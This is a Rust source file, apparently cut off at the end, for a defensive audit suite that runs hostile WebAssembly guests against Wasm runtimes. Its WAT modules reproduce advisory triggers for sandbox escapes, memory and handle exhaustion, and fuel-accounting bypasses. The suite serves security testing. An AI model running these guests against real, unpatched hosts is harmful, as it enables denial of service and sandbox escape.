//! Hostile WebAssembly guests: an audit suite for any Wasm embedding.
//!
//! Each [`HostileGuest`] is a small module that attacks the host in one
//! known way:
//! - runaway CPU
//! - memory and table growth
//! - oversized host copies
//! - WASI handle floods
//! - sandbox escapes
//! - blocking host calls
//! - malformed input
//!
//! Each guest lists the outcomes that count as *contained*.
//!
//! The crate does not depend on any runtime. [`audit_with`] runs the suite
//! through a closure that you implement for your embedder (Wasmtime,
//! Wasmer, WasmEdge, ...). The `wasm-hostile export <dir>` command writes
//! every guest as a `.wasm` file plus a `manifest.json` for embedders in
//! other languages.
//!
//! [`differential_guest`] generates random guests for differential testing:
//! any two correct runtimes print the same output for the same guest
//! (`wasm-hostile generate <dir>`).
//!
//! ```
//! use std::time::Duration;
//! use wasm_hostile::{audit_with, Observed, Stop};
//!
//! // A fake embedder that stops everything for running out of fuel.
//! let report = audit_with(Duration::from_secs(5), |_guest| {
//!     Observed::Violation(Stop::FuelExhausted)
//! });
//! assert!(!report.passed()); // traps, escapes, invalid modules... are not fuel
//! ```
//!
//! The audit catches panics, wrong outcomes and slow containment. It cannot
//! catch a process abort (for example an allocation failure): run the audit
//! in a child process, as a test binary, to see those.

#![forbid(unsafe_code)]
#![warn(missing_docs)]

use std::fmt;
use std::panic::{AssertUnwindSafe, catch_unwind};
use std::time::{Duration, Instant};

mod generate;
pub use generate::differential_guest;

/// Why an embedder stopped a guest. Map your runtime's errors onto these.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
#[non_exhaustive]
pub enum Stop {
    /// Imports were refused before the guest ran.
    ImportDenied,
    /// The module was refused for its size before compiling.
    ModuleTooLarge,
    /// A deterministic instruction budget ran out.
    FuelExhausted,
    /// A wall-clock limit passed.
    Timeout,
    /// A memory limit (linear memory, or memory the host allocates for the
    /// guest) was reached.
    MemoryLimit,
    /// A table-size limit was reached.
    TableLimit,
    /// The guest exhausted its stack.
    StackOverflow,
    /// The guest holds the maximum number of host handles (files, streams).
    ResourceLimit,
    /// One host call tried to copy more data than allowed.
    HostcallTooLarge,
}

impl Stop {
    /// Stable kebab-case name, used in `manifest.json`.
    pub fn as_str(self) -> &'static str {
        match self {
            Stop::ImportDenied => "import-denied",
            Stop::ModuleTooLarge => "module-too-large",
            Stop::FuelExhausted => "fuel-exhausted",
            Stop::Timeout => "timeout",
            Stop::MemoryLimit => "memory-limit",
            Stop::TableLimit => "table-limit",
            Stop::StackOverflow => "stack-overflow",
            Stop::ResourceLimit => "resource-limit",
            Stop::HostcallTooLarge => "hostcall-too-large",
        }
    }
}

/// Where a guest's bytes come from.
#[derive(Debug, Clone, Copy)]
pub enum GuestSource {
    /// WebAssembly text.
    Wat(&'static str),
    /// Raw bytes, possibly invalid.
    Bytes(&'static [u8]),
    /// Bytes built at runtime (used for large inputs).
    Generated(fn() -> Vec<u8>),
}

/// One outcome the audit accepts as safe.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Expect {
    /// The guest exited with this code.
    Exit(i32),
    /// The embedder stopped the guest with this violation.
    Violation(Stop),
    /// The guest trapped.
    Trap,
    /// The embedder rejected the module as invalid.
    Invalid,
}

/// What an embedder reports after running a guest.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Observed {
    /// The guest exited with this code.
    Exit(i32),
    /// The guest was stopped by a policy limit.
    Violation(Stop),
    /// The guest trapped.
    Trap,
    /// The module was rejected as invalid.
    Invalid,
    /// Anything else, such as a setup error.
    Other(String),
}

impl Observed {
    fn matches(&self, e: Expect) -> bool {
        match (self, e) {
            (Self::Exit(a), Expect::Exit(b)) => *a == b,
            (Self::Violation(a), Expect::Violation(b)) => *a == b,
            (Self::Trap, Expect::Trap) | (Self::Invalid, Expect::Invalid) => true,
            _ => false,
        }
    }
}

/// One attack.
#[derive(Debug, Clone, Copy)]
pub struct HostileGuest {
    /// Stable identifier, such as `"infinite-loop"`.
    pub id: &'static str,
    /// What the guest attacks.
    pub threat: &'static str,
    /// Module source.
    pub source: GuestSource,
    /// The guest imports WASI. Refusing the import is always contained.
    pub uses_wasi: bool,
    /// Outcomes that count as contained.
    pub contained: &'static [Expect],
}

impl HostileGuest {
    /// The module as binary WebAssembly (WAT sources are assembled).
    pub fn bytes(&self) -> Vec<u8> {
        match self.source {
            // Every bundled WAT source assembles (checked by a test); falling
            // back to the text keeps this infallible.
            GuestSource::Wat(s) => wat::parse_str(s).unwrap_or_else(|_| s.as_bytes().to_vec()),
            GuestSource::Bytes(b) => b.to_vec(),
            GuestSource::Generated(f) => f(),
        }
    }

    /// Whether the guest is a WebAssembly component rather than a core module.
    pub fn is_component(&self) -> bool {
        // Preamble: magic, then version 0x0d and layer 1 for components.
        self.bytes().get(4..8) == Some(&[0x0d, 0x00, 0x01, 0x00])
    }

    /// Whether `observed` counts as contained for this guest.
    pub fn is_contained(&self, observed: &Observed) -> bool {
        if *observed == Observed::Violation(Stop::ImportDenied) {
            return true;
        }
        self.contained.iter().any(|e| observed.matches(*e))
    }
}

/// Result for one guest.
#[derive(Debug, Clone)]
pub struct Finding {
    /// Guest id.
    pub id: &'static str,
    /// Guest threat description.
    pub threat: &'static str,
    /// What the embedder reported, or why the check failed.
    pub observed: String,
    /// Time the embedder took.
    pub elapsed: Duration,
    /// `true` when the outcome was contained in time.
    pub passed: bool,
}

/// Results for the whole suite.
#[derive(Debug, Clone)]
pub struct AuditReport {
    /// One finding per guest, in suite order.
    pub findings: Vec<Finding>,
}

impl AuditReport {
    /// `true` when every guest was contained.
    pub fn passed(&self) -> bool {
        self.findings.iter().all(|f| f.passed)
    }

    /// Findings that failed.
    pub fn failures(&self) -> impl Iterator<Item = &Finding> {
        self.findings.iter().filter(|f| !f.passed)
    }
}

impl fmt::Display for AuditReport {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        for x in &self.findings {
            let mark = if x.passed { "PASS" } else { "FAIL" };
            writeln!(
                f,
                "{mark} {:<24} {:>7.1} ms  {}",
                x.id,
                x.elapsed.as_secs_f64() * 1000.0,
                x.observed
            )?;
            if !x.passed {
                writeln!(f, "     threat: {}", x.threat)?;
            }
        }
        let failed = self.failures().count();
        write!(
            f,
            "{} of {} contained",
            self.findings.len() - failed,
            self.findings.len()
        )
    }
}

/// Runs every guest of [`guests`] through `run` and checks the outcome.
///
/// A guest fails if `run` panics, returns an outcome not in its contained
/// list, or takes longer than `max_wall`.
pub fn audit_with(max_wall: Duration, run: impl FnMut(&HostileGuest) -> Observed) -> AuditReport {
    audit_guests_with(guests(), max_wall, run)
}

/// Like [`audit_with`], for any list of guests, such as [`cve_guests`].
pub fn audit_guests_with(
    suite: &[HostileGuest],
    max_wall: Duration,
    mut run: impl FnMut(&HostileGuest) -> Observed,
) -> AuditReport {
    let findings = suite
        .iter()
        .map(|g| {
            let start = Instant::now();
            let result = catch_unwind(AssertUnwindSafe(|| run(g)));
            let elapsed = start.elapsed();
            let (observed, passed) = match result {
                Err(_) => ("host panicked".to_owned(), false),
                Ok(o) if elapsed > max_wall => {
                    (format!("{o:?}, but slower than {max_wall:?}"), false)
                }
                Ok(o) => {
                    let ok = g.is_contained(&o);
                    (format!("{o:?}"), ok)
                }
            };
            Finding {
                id: g.id,
                threat: g.threat,
                observed,
                elapsed,
                passed,
            }
        })
        .collect();
    AuditReport { findings }
}

use Expect::{Exit, Invalid, Trap, Violation as V};
use Stop as K;

const RUNAWAY: &[Expect] = &[V(K::FuelExhausted), V(K::Timeout)];

/// The suite, in a stable order.
pub fn guests() -> &'static [HostileGuest] {
    GUESTS
}

/// Regression guests for published runtime vulnerabilities, kept apart from
/// [`guests`] so the main suite's results stay comparable across versions.
///
/// Most come from Wasmtime advisories, chiefly the resource-exhaustion class
/// that began with GHSA-852m-cvvp-9p4w (CVE-2026-27204) and its fuel and
/// handle-accounting follow-ups. Others reproduce the same primitive as
/// reported against Wasmer, WAMR and WasmEdge, so any embedder can check it.
///
/// Each reproduces the trigger of one advisory; a fixed runtime contains it.
/// The id names the CVE, or the GHSA when there is no CVE. The WASI guests
/// need a preopened directory as fd 3 to reach the bug (without one they are
/// trivially contained). Three guests are WASI 0.2 components rather than
/// core modules ([`HostileGuest::is_component`]); embedders without
/// component support can report them as [`Stop::ImportDenied`].
pub fn cve_guests() -> &'static [HostileGuest] {
    CVE_GUESTS
}

static CVE_GUESTS: &[HostileGuest] = &[
    HostileGuest {
        id: "cve-2023-26489-amode",
        threat: "CVE-2023-26489: Cranelift on x86_64 folded `i32.shl` by 1-3 into the address \
                 mode and computed a 35-bit address; loads at (x << k) must wrap at 32 bits",
        source: GuestSource::Wat(
            r#"(module
                 (memory (export "memory") 1)
                 (data (i32.const 0) "\5a\5a\5a\5a")
                 (data (i32.const 8) "\00\00\00\20\00\00\00\40\00\00\00\80")
                 (func (export "_start")
                   ;; 0x20000000 << 3, 0x40000000 << 2 and 0x80000000 << 1 are all 0 in i32
                   (if (i32.ne (i32.load (i32.shl (i32.load (i32.const 8)) (i32.const 3)))
                               (i32.const 0x5a5a5a5a)) (then unreachable))
                   (if (i32.ne (i32.load (i32.shl (i32.load (i32.const 12)) (i32.const 2)))
                               (i32.const 0x5a5a5a5a)) (then unreachable))
                   (if (i32.ne (i32.load (i32.shl (i32.load (i32.const 16)) (i32.const 1)))
                               (i32.const 0x5a5a5a5a)) (then unreachable))))"#,
        ),
        uses_wasi: false,
        contained: &[Exit(0)],
    },
    HostileGuest {
        id: "cve-2024-51745-device-name",
        threat: "CVE-2024-51745: on Windows, `COM\u{b9}` and `LPT\u{2070}` (superscript digits) \
                 name devices in every directory; opening them through a preopen must fail",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "path_open"
                   (func $open (param i32 i32 i32 i32 i32 i64 i64 i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 1)
                 (data (i32.const 16) "COM\c2\b9")
                 (data (i32.const 32) "LPT\e2\81\b0")
                 (func (export "_start")
                   (call $exit (i32.or
                     (i32.eqz (call $open (i32.const 3) (i32.const 0) (i32.const 16) (i32.const 5)
                       (i32.const 0) (i64.const 2) (i64.const 0) (i32.const 0) (i32.const 8)))
                     (i32.eqz (call $open (i32.const 3) (i32.const 0) (i32.const 32) (i32.const 6)
                       (i32.const 0) (i64.const 2) (i64.const 0) (i32.const 0) (i32.const 8)))))))"#,
        ),
        uses_wasi: true,
        contained: &[Exit(0)],
    },
    HostileGuest {
        id: "cve-2025-53901-fd-renumber",
        threat: "CVE-2025-53901: `fd_renumber(x, x)` corrupted the WASIp1 descriptor table and \
                 the next `path_open` panicked the host",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "fd_renumber" (func $renumber (param i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "path_open"
                   (func $open (param i32 i32 i32 i32 i32 i64 i64 i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 1)
                 (data (i32.const 16) ".")
                 (func (export "_start")
                   (drop (call $renumber (i32.const 1) (i32.const 1)))
                   (drop (call $renumber (i32.const 3) (i32.const 3)))
                   ;; open the preopen itself as a directory: allocates a new descriptor
                   (drop (call $open (i32.const 3) (i32.const 0) (i32.const 16) (i32.const 1)
                     (i32.const 2) (i64.const 2) (i64.const 0) (i32.const 0) (i32.const 8)))
                   (call $exit (i32.const 0))))"#,
        ),
        uses_wasi: true,
        contained: &[Exit(0)],
    },
    HostileGuest {
        id: "cve-2026-27204-iovec-amplify",
        threat: "CVE-2026-27204: one fd_write whose 4,096 iovecs all point at the same 64 KiB, \
                 asking the host to gather 256 MiB; fails if more than 16 MiB is accepted",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "fd_write"
                   (func $write (param i32 i32 i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 2)
                 (func (export "_start") (local $i i32)
                   (loop $fill
                     (i32.store (i32.add (i32.const 1024) (i32.shl (local.get $i) (i32.const 3)))
                       (i32.const 65536))
                     (i32.store (i32.add (i32.const 1028) (i32.shl (local.get $i) (i32.const 3)))
                       (i32.const 65536))
                     (local.set $i (i32.add (local.get $i) (i32.const 1)))
                     (br_if $fill (i32.lt_u (local.get $i) (i32.const 4096))))
                   (call $exit
                     (i32.and
                       (i32.eqz (call $write (i32.const 1) (i32.const 1024) (i32.const 4096) (i32.const 0)))
                       (i32.gt_u (i32.load (i32.const 0)) (i32.const 16777216))))))"#,
        ),
        uses_wasi: true,
        contained: &[Exit(0), V(K::HostcallTooLarge), V(K::MemoryLimit), Trap],
    },
    HostileGuest {
        id: "cve-2026-27204-path-length",
        threat: "CVE-2026-27204: a 16 MiB path for path_open; the host must refuse it without \
                 copying or allocating for it",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "path_open"
                   (func $open (param i32 i32 i32 i32 i32 i64 i64 i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 258)
                 (func (export "_start")
                   (memory.fill (i32.const 65536) (i32.const 0x61) (i32.const 16777216))
                   (call $exit (i32.eqz (call $open (i32.const 3) (i32.const 0) (i32.const 65536)
                     (i32.const 16777216) (i32.const 0) (i64.const 2) (i64.const 0) (i32.const 0)
                     (i32.const 8))))))"#,
        ),
        uses_wasi: true,
        contained: &[Exit(0), V(K::HostcallTooLarge), V(K::MemoryLimit), Trap],
    },
    HostileGuest {
        id: "cve-2026-27204-readdir-length",
        threat: "CVE-2026-27204: fd_readdir with a 4 GiB buffer length on a 64 KiB memory; the \
                 host must not size an allocation from the guest's length",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "fd_readdir"
                   (func $readdir (param i32 i32 i32 i64 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 1)
                 (func (export "_start")
                   (drop (call $readdir (i32.const 3) (i32.const 64) (i32.const 0xFFFFFFF0)
                     (i64.const 0) (i32.const 0)))
                   (call $exit (i32.const 0))))"#,
        ),
        uses_wasi: true,
        contained: &[Exit(0), V(K::HostcallTooLarge), V(K::MemoryLimit), Trap],
    },
    HostileGuest {
        id: "ghsa-p7h3-random-get-length",
        threat: "GHSA-p7h3-r7cm-8wrm (Wasmer): random_get with a 4 GiB length; the host allocated \
                 `vec![0; len]` before checking it against guest memory",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "random_get"
                   (func $rand (param i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 1)
                 (func (export "_start")
                   (call $exit (i32.eqz (call $rand (i32.const 0) (i32.const 0xFFFFFFFF))))))"#,
        ),
        uses_wasi: true,
        contained: &[Exit(0), V(K::HostcallTooLarge), V(K::MemoryLimit), Trap],
    },
    HostileGuest {
        id: "ghsa-xprp-poll-oneoff-capacity",
        threat: "GHSA-xprp-5pr8-379j (Wasmer): poll_oneoff with 268 million subscriptions on a \
                 64 KiB memory; the host reserved capacity for all of them before reading any",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "poll_oneoff"
                   (func $poll (param i32 i32 i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 1)
                 (func (export "_start")
                   (call $exit (i32.eqz (call $poll (i32.const 0) (i32.const 0)
                     (i32.const 0x0FFFFFFF) (i32.const 16))))))"#,
        ),
        uses_wasi: true,
        contained: &[Exit(0), V(K::HostcallTooLarge), V(K::MemoryLimit), Trap],
    },
    HostileGuest {
        id: "cve-2025-69261-iovec-wrap",
        threat: "CVE-2025-69261 (WasmEdge): an fd_write iovec at 0xFFFFFFF0 of length 32 wraps \
                 the 32-bit bounds check; the host must refuse it",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "fd_write"
                   (func $write (param i32 i32 i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 1)
                 (func (export "_start")
                   (i32.store (i32.const 0) (i32.const 0xFFFFFFF0))
                   (i32.store (i32.const 4) (i32.const 32))
                   (call $exit (i32.eqz
                     (call $write (i32.const 1) (i32.const 0) (i32.const 1) (i32.const 8))))))"#,
        ),
        uses_wasi: true,
        contained: &[Exit(0), V(K::HostcallTooLarge), Trap],
    },
    HostileGuest {
        id: "cve-2026-54786-renumber-leak",
        threat: "CVE-2026-54786: fd_renumber onto a live descriptor did not close the host \
                 handle it replaced; 2,000 open-and-renumber rounds exhaust a leaking host's \
                 descriptors (exit 1 when an open or renumber fails)",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "path_open"
                   (func $open (param i32 i32 i32 i32 i32 i64 i64 i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "fd_renumber" (func $renumber (param i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 1)
                 (data (i32.const 16) ".")
                 (func $open_dot (result i32)
                   (if (call $open (i32.const 3) (i32.const 0) (i32.const 16) (i32.const 1)
                         (i32.const 2) (i64.const 2) (i64.const 0) (i32.const 0) (i32.const 8))
                     (then (call $exit (i32.const 1))))
                   (i32.load (i32.const 8)))
                 (func (export "_start") (local $target i32) (local $i i32)
                   (local.set $target (call $open_dot))
                   (loop $l
                     (if (call $renumber (call $open_dot) (local.get $target))
                       (then (call $exit (i32.const 1))))
                     (local.set $i (i32.add (local.get $i) (i32.const 1)))
                     (br_if $l (i32.lt_u (local.get $i) (i32.const 2000))))
                   (call $exit (i32.const 0))))"#,
        ),
        uses_wasi: true,
        contained: &[
            Exit(0),
            V(K::ResourceLimit),
            V(K::FuelExhausted),
            V(K::Timeout),
        ],
    },
    HostileGuest {
        id: "cve-2026-115380-poll-oneoff",
        threat: "CVE-2026-115380: poll_oneoff with 128 subscriptions in a loop; the host's \
                 per-subscription work is not charged fuel, so only a time limit (or a handle \
                 limit below 128) stops it",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "poll_oneoff"
                   (func $poll (param i32 i32 i32 i32) (result i32)))
                 (memory (export "memory") 1)
                 (func (export "_start") (local $i i32) (local $p i32)
                   ;; 128 relative clock subscriptions of 48 bytes, timeout 0
                   (loop $fill
                     (local.set $p (i32.mul (local.get $i) (i32.const 48)))
                     (i64.store (local.get $p) (i64.extend_i32_u (local.get $i)))
                     (i32.store8 (i32.add (local.get $p) (i32.const 8)) (i32.const 0))
                     (i32.store (i32.add (local.get $p) (i32.const 16)) (i32.const 1))
                     (local.set $i (i32.add (local.get $i) (i32.const 1)))
                     (br_if $fill (i32.lt_u (local.get $i) (i32.const 128))))
                   (loop $flood
                     (drop (call $poll (i32.const 0) (i32.const 8192) (i32.const 128)
                       (i32.const 16384)))
                     (br $flood))))"#,
        ),
        uses_wasi: true,
        contained: &[V(K::FuelExhausted), V(K::Timeout), V(K::ResourceLimit)],
    },
    HostileGuest {
        id: "cve-2026-115380-preview0",
        threat: "CVE-2026-115380: the same poll_oneoff flood through WASI preview 0 \
                 (`wasi_unstable`), which the Wasmtime CLI linked by default",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_unstable" "poll_oneoff"
                   (func $poll (param i32 i32 i32 i32) (result i32)))
                 (memory (export "memory") 1)
                 (func (export "_start")
                   (loop $flood
                     (drop (call $poll (i32.const 0) (i32.const 8192) (i32.const 128)
                       (i32.const 16384)))
                     (br $flood))))"#,
        ),
        uses_wasi: true,
        contained: RUNAWAY,
    },
    HostileGuest {
        id: "cve-2026-115390-call-ref-fuel",
        threat: "CVE-2026-115390: `call_ref` inside `try_table` dropped the callee's fuel, so a \
                 binary recursion of depth 60 ran on exponentially more work than it was charged",
        source: GuestSource::Wat(
            r#"(module
                 (type $f (func (param i32)))
                 (tag $e)
                 (elem declare func $r)
                 (func $r (type $f) (param $d i32)
                   (if (i32.eqz (local.get $d)) (then (return)))
                   (block $h
                     (try_table (catch_all $h)
                       (call_ref $f (i32.sub (local.get $d) (i32.const 1)) (ref.func $r))
                       (call_ref $f (i32.sub (local.get $d) (i32.const 1)) (ref.func $r))
                       (throw $e))))
                 (func (export "_start") (call $r (i32.const 60))))"#,
        ),
        uses_wasi: false,
        contained: &[V(K::FuelExhausted), V(K::Timeout), Invalid],
    },
    HostileGuest {
        id: "ghsa-pv4f-licm-fuel",
        threat: "GHSA-pv4f-cfmc-gph7: Cranelift loop-invariant code motion moved expensive work \
                 away from its fuel check, so time grew faster than fuel; a 2^32-iteration loop \
                 over loop-invariant division, repeated forever",
        source: GuestSource::Wat(
            r#"(module
                 (func (export "_start") (local $i i32) (local $x i64) (local $k i64)
                   (local.set $k (i64.const 0x123456789))
                   (loop $outer
                     (loop $inner
                       (local.set $x (i64.add (local.get $x)
                         (i64.div_u (i64.mul (local.get $k) (local.get $k))
                                    (i64.add (local.get $k) (i64.const 1)))))
                       (local.set $i (i32.add (local.get $i) (i32.const 1)))
                       (br_if $inner (local.get $i)))
                     (local.set $k (i64.add (local.get $k) (local.get $x)))
                     (br $outer))))"#,
        ),
        uses_wasi: false,
        contained: RUNAWAY,
    },
    HostileGuest {
        id: "cve-2026-104855-bulk-preempt",
        threat: "CVE-2026-104855: interrupting `memory.fill` and `memory.copy` mid-operation left \
                 the VM in a broken state; 16 MiB fills and copies forever, stopped by fuel or time",
        source: GuestSource::Wat(
            r#"(module
                 (memory (export "memory") 256)
                 (func (export "_start")
                   (loop $l
                     (memory.fill (i32.const 0) (i32.const 0x2a) (i32.const 16777216))
                     (memory.copy (i32.const 1) (i32.const 0) (i32.const 16777215))
                     (br $l))))"#,
        ),
        uses_wasi: false,
        contained: RUNAWAY,
    },
    HostileGuest {
        id: "cve-2025-58749-fill-high",
        threat: "CVE-2025-58749 (WAMR): `memory.fill` at an address at or above 2 GiB hung the \
                 runtime instead of trapping",
        source: GuestSource::Wat(
            r#"(module
                 (memory (export "memory") 1)
                 (func (export "_start")
                   (memory.fill (i32.const 0x80000000) (i32.const 0) (i32.const 16))))"#,
        ),
        uses_wasi: false,
        contained: &[Trap],
    },
    HostileGuest {
        id: "cve-2026-44216-table64-grow",
        threat: "CVE-2026-44216: growing a 64-bit table past the host address space tripped \
                 checked arithmetic and panicked the host; growth must fail (or be refused)",
        source: GuestSource::Wat(
            r#"(module
                 (table $t i64 0 funcref)
                 (func (export "_start")
                   (if (i64.ne (table.grow $t (ref.null func) (i64.const 0x7FFFFFFFFFFFFFFF))
                               (i64.const -1))
                     (then unreachable))))"#,
        ),
        uses_wasi: false,
        contained: &[Exit(0), V(K::TableLimit), V(K::MemoryLimit), Invalid],
    },
    HostileGuest {
        id: "cve-2026-44216-table64-initial",
        threat: "CVE-2026-44216: a 64-bit table whose initial size exceeds the host address space",
        source: GuestSource::Wat(
            r#"(module
                 (table i64 0xFFFFFFFFFFFF funcref)
                 (func (export "_start")))"#,
        ),
        uses_wasi: false,
        contained: &[V(K::TableLimit), V(K::MemoryLimit), Invalid],
    },
    HostileGuest {
        id: "cve-2026-88612-ref-cast-null",
        threat: "CVE-2026-88612 (WasmEdge): `ref.cast` of a null reference dereferenced null in \
                 the host; it must trap",
        source: GuestSource::Wat(
            r#"(module
                 (type $s (struct))
                 (func (export "_start")
                   (drop (ref.cast (ref $s) (ref.null none)))))"#,
        ),
        uses_wasi: false,
        contained: &[Trap, Invalid],
    },
    HostileGuest {
        id: "ghsa-f2pq-drive-prefix",
        threat: "GHSA-f2pq-268w-886c: on Windows, a drive-prefixed path component (`C:`, \
                 `C:/Windows`, `C:x`) left the preopen; every open must fail",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "path_open"
                   (func $open (param i32 i32 i32 i32 i32 i64 i64 i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 1)
                 (data (i32.const 16) "C:")
                 (data (i32.const 32) "C:/Windows")
                 (data (i32.const 48) "C:x")
                 (func $opens (param $p i32) (param $n i32) (param $oflags i32) (result i32)
                   (i32.eqz (call $open (i32.const 3) (i32.const 0) (local.get $p) (local.get $n)
                     (local.get $oflags) (i64.const 2) (i64.const 0) (i32.const 0) (i32.const 8))))
                 (func (export "_start")
                   (call $exit (i32.or (i32.or
                     (call $opens (i32.const 16) (i32.const 2) (i32.const 2))
                     (call $opens (i32.const 32) (i32.const 10) (i32.const 2)))
                     (call $opens (i32.const 48) (i32.const 3) (i32.const 0))))))"#,
        ),
        uses_wasi: true,
        contained: &[Exit(0)],
    },
    HostileGuest {
        id: "ghsa-6376-symlink-dotdot",
        threat: "GHSA-6376-4g4v-95wh (WasmEdge): `path_symlink` to `..` escaped the preopen; \
                 opening the link as a directory must fail",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "path_symlink"
                   (func $symlink (param i32 i32 i32 i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "path_open"
                   (func $open (param i32 i32 i32 i32 i32 i64 i64 i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 1)
                 (data (i32.const 16) "..")
                 (data (i32.const 32) "up")
                 (func (export "_start")
                   (drop (call $symlink (i32.const 16) (i32.const 2) (i32.const 3) (i32.const 32)
                     (i32.const 2)))
                   ;; lookupflags SYMLINK_FOLLOW, oflags DIRECTORY
                   (call $exit (i32.eqz (call $open (i32.const 3) (i32.const 1) (i32.const 32)
                     (i32.const 2) (i32.const 2) (i64.const 2) (i64.const 0) (i32.const 0)
                     (i32.const 8))))))"#,
        ),
        uses_wasi: true,
        contained: &[Exit(0)],
    },
    HostileGuest {
        id: "ghsa-q554-component-handles",
        threat: "GHSA-q554-3cjc-rx7p: `resource.new` in a loop grew the component handle table, \
                 which no store-wide limit charged; exits 1 after a million live handles",
        source: GuestSource::Wat(HANDLE_FLOOD_COMPONENT),
        uses_wasi: true,
        contained: &[
            Trap,
            V(K::ResourceLimit),
            V(K::MemoryLimit),
            V(K::FuelExhausted),
        ],
    },
    HostileGuest {
        id: "cve-2026-115381-write-zeroes",
        threat: "CVE-2026-115381: `output-stream.write-zeroes` of 1 TiB on stdout made an \
                 unlimited host allocation; exits 1 if the host accepts it",
        source: GuestSource::Bytes(include_bytes!("components/write_zeroes.wasm")),
        uses_wasi: true,
        contained: &[Exit(0), Trap, V(K::HostcallTooLarge), V(K::MemoryLimit)],
    },
    HostileGuest {
        id: "ghsa-5m8g-empty-writes",
        threat: "GHSA-5m8g-xhq4-4h93: zero-length stream writes consumed no write budget and \
                 queued 32 host bytes each; ten million of them on stdout",
        source: GuestSource::Bytes(include_bytes!("components/empty_writes.wasm")),
        uses_wasi: true,
        contained: &[
            Exit(0),
            Trap,
            V(K::FuelExhausted),
            V(K::Timeout),
            V(K::MemoryLimit),
        ],
    },
];

/// A WASI 0.2 command that creates its own resource handles until the host
/// stops it, then reports failure through `wasi:cli/exit`.
const HANDLE_FLOOD_COMPONENT: &str = r#"(component
  (import "wasi:cli/exit@0.2.0" (instance $exit
    (export "exit" (func (param "status" (result))))))
  (alias export $exit "exit" (func $exit-fn))
  (core func $exit-core (canon lower (func $exit-fn)))
  (type $r (resource (rep i32)))
  (core func $new (canon resource.new $r))
  (core module $m
    (import "host" "new" (func $new (param i32) (result i32)))
    (import "host" "exit" (func $exit (param i32)))
    (func (export "run") (result i32) (local $i i32)
      (loop $l
        (drop (call $new (local.get $i)))
        (local.set $i (i32.add (local.get $i) (i32.const 1)))
        (br_if $l (i32.lt_u (local.get $i) (i32.const 1000000))))
      (call $exit (i32.const 1))
      (i32.const 1)))
  (core instance $host (export "new" (func $new)) (export "exit" (func $exit-core)))
  (core instance $i (instantiate $m (with "host" (instance $host))))
  (func $run (result (result)) (canon lift (core func $i "run")))
  (instance $run-instance (export "run" (func $run)))
  (export "wasi:cli/run@0.2.0" (instance $run-instance)))"#;

/// Host resource-isolation attacks from Yu et al., *Exploring and Exploiting
/// the Resource Isolation Attack Surface of WebAssembly Containers* (USENIX
/// Security 2025), written by a third party rather than with an embedder in
/// mind. Kept apart from [`guests`] so the main suite's results stay
/// comparable across versions.
///
/// The paper attacks Wasmtime 24 and Wasmer 4.3 through legitimate WASI calls
/// that cost the host more than the guest (its sec. 5, Tables 2 to 4): sync
/// and file-operation floods, small and large chunked reads and writes,
/// device reads, packet floods, and discusses inode and thread exhaustion
/// (sec. 4). Each has a guest here, written for WASI preview 1 with a
/// preopened directory as fd 3. The paper reaches devices by mapping the
/// host's `/dev` into the guest and sends packets over WASIX sockets; the
/// `device-read` and `packet-flood` guests try the same through what a
/// default embedding grants (the preopen and any socket descriptor), so they
/// test that those paths are closed rather than measuring the flood.
///
/// Rate attacks (`sync-flood`, `file-churn`) do damage for as long as they
/// run, so a time or fuel limit contains them. Accumulating attacks
/// (`inode-flood`, `disk-fill`) leave their damage on disk, so they exit 1
/// once they reach an amount no policy implies (100,000 files, 1 GiB) and 0
/// as soon as the host refuses.
pub fn resource_guests() -> &'static [HostileGuest] {
    RESOURCE_GUESTS
}

static RESOURCE_GUESTS: &[HostileGuest] = &[
    HostileGuest {
        id: "read-flood",
        threat: "Yu et al. 2025, sec. 5.2 (read, small chunks): reads one byte at offset 0 of a \
                 4 KiB file forever; each call costs host CPU the guest is not charged for",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "path_open"
                   (func $open (param i32 i32 i32 i32 i32 i64 i64 i32 i32) (result i32)))
